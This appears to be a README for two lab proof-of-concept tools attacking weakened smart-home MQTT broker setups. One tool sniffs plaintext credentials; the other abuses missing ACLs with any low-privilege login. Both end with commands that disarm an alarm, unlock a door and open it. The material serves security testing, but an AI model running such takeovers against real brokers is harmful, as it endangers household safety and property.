# Smart-home takeover PoCs — LAB USE ONLY

Two proof-of-concept attacks, one per weakened broker scenario. Both end the
same way — read all household state, then `DISARM → UNLOCK → OPEN` — but differ
in how the attacker gets a working credential:

| Tool | Scenario | Entry | Threat model |
|------|----------|-------|--------------|
| `no_tls_takeover.py` | `config_no_tls` (plaintext `1883`, no ACL) | **sniff** a credential off the cleartext wire | [`MODEL_no_tls.md`](MODEL_no_tls.md) |
| `no_acl_takeover.py` | `config_no_acl` (TLS `8883`, no ACL) | **bring** any one valid credential (TLS blocks sniffing) | [`MODEL_no_acl.md`](MODEL_no_acl.md) |

## Install (isolated venv)

```bash
cd scripts/takeover
python3 -m venv .venv
.venv/bin/pip install -r requirements.txt
```

`paho-mqtt` is used by both; `scapy` is only needed for the live sniff in
`no_tls_takeover.py`.

## Safety (both tools)

Reading is the default and harmless. Actuation (`--takeover` / `--restore`) is
gated behind `--arm`; `--restore --arm` reverses the break-in
(`CLOSE → LOCK → ARM → LED OFF`). Credentials are never written to disk.

---

## 1. `no_tls_takeover.py` — no TLS + no ACL

Sniff a credential off the plaintext wire, then take over. See [`MODEL_no_tls.md`](MODEL_no_tls.md).

**Prerequisites**
- Broker on the **`config_no_tls`** scenario (`tcp/1883`). It uses a flat
  password file, so create one first (on the Pi, gitignored):
  ```bash
  mosquitto_passwd -c configs/config_no_tls/passwords <user>
  docker compose up -d mosquitto_no_tls
  ```
- A device/dashboard/client that `CONNECT`s while you capture. With no ACLs,
  **any** captured credential works.
- You must be positioned to see the traffic (on the Pi, a mirror/SPAN port, or
  an ARP-spoofed MITM). This tool does **not** do that.

**Usage** — live sniff needs **root**, using the venv's interpreter (plain
`sudo python3` would miss `scapy`/`paho`):
```bash
# read-only: sniff a credential, connect, dump smarthome/# state (safe)
sudo .venv/bin/python no_tls_takeover.py --iface en0

# full break-in (gated): DISARM -> UNLOCK -> OPEN
sudo .venv/bin/python no_tls_takeover.py --iface en0 --takeover --arm

# undo (no root needed with --user)
.venv/bin/python no_tls_takeover.py --user <user> --restore --arm
```

Offline alternative (no root, no live capture):
```bash
sudo tcpdump -i en0 'tcp port 1883' -w mqtt.pcap     # capture separately
.venv/bin/python no_tls_takeover.py --pcap mqtt.pcap --takeover --arm
```

Knobs: `--count N`, `--sniff-timeout SECS`, `--read-timeout SECS`.

---

## 2. `no_acl_takeover.py` — no ACL (TLS intact)

TLS blocks sniffing, so bring any one valid credential; no ACL means even a
low-privilege account owns the house. See [`MODEL_no_acl.md`](MODEL_no_acl.md).

**Prerequisites**
- Broker on the **`config_no_acl`** scenario (`tcp/8883`, TLS) with a flat
  password file:
  ```bash
  mosquitto_passwd -c configs/config_no_acl/passwords <user>
  docker compose up -d mosquitto_no_acl
  ```
- One valid credential (any role — e.g. a `guest` password).
- The broker's public CA at `~/mqtt-ca/ca.crt` (override with `--ca`).

**Usage** — no root, no sniffing:
```bash
# read-only: connect as a low-priv account, dump smarthome/# + $SYS/#
MQTT_TAKEOVER_PASSWORD=... .venv/bin/python no_acl_takeover.py --user guest

# full break-in (gated): DISARM -> UNLOCK -> OPEN
MQTT_TAKEOVER_PASSWORD=... .venv/bin/python no_acl_takeover.py --user guest --takeover --arm

# undo
MQTT_TAKEOVER_PASSWORD=... .venv/bin/python no_acl_takeover.py --user guest --restore --arm
```

Password comes from `--password`, `$MQTT_TAKEOVER_PASSWORD`, or an interactive
prompt. Knobs: `--host` (must match the cert SAN), `--ca`, `--read-timeout SECS`.

---

## Tests

```bash
python3 -m unittest test_parse_connect -v   # MQTT CONNECT parser (stdlib only)
```

Run either tool with `--help` for the full option list.
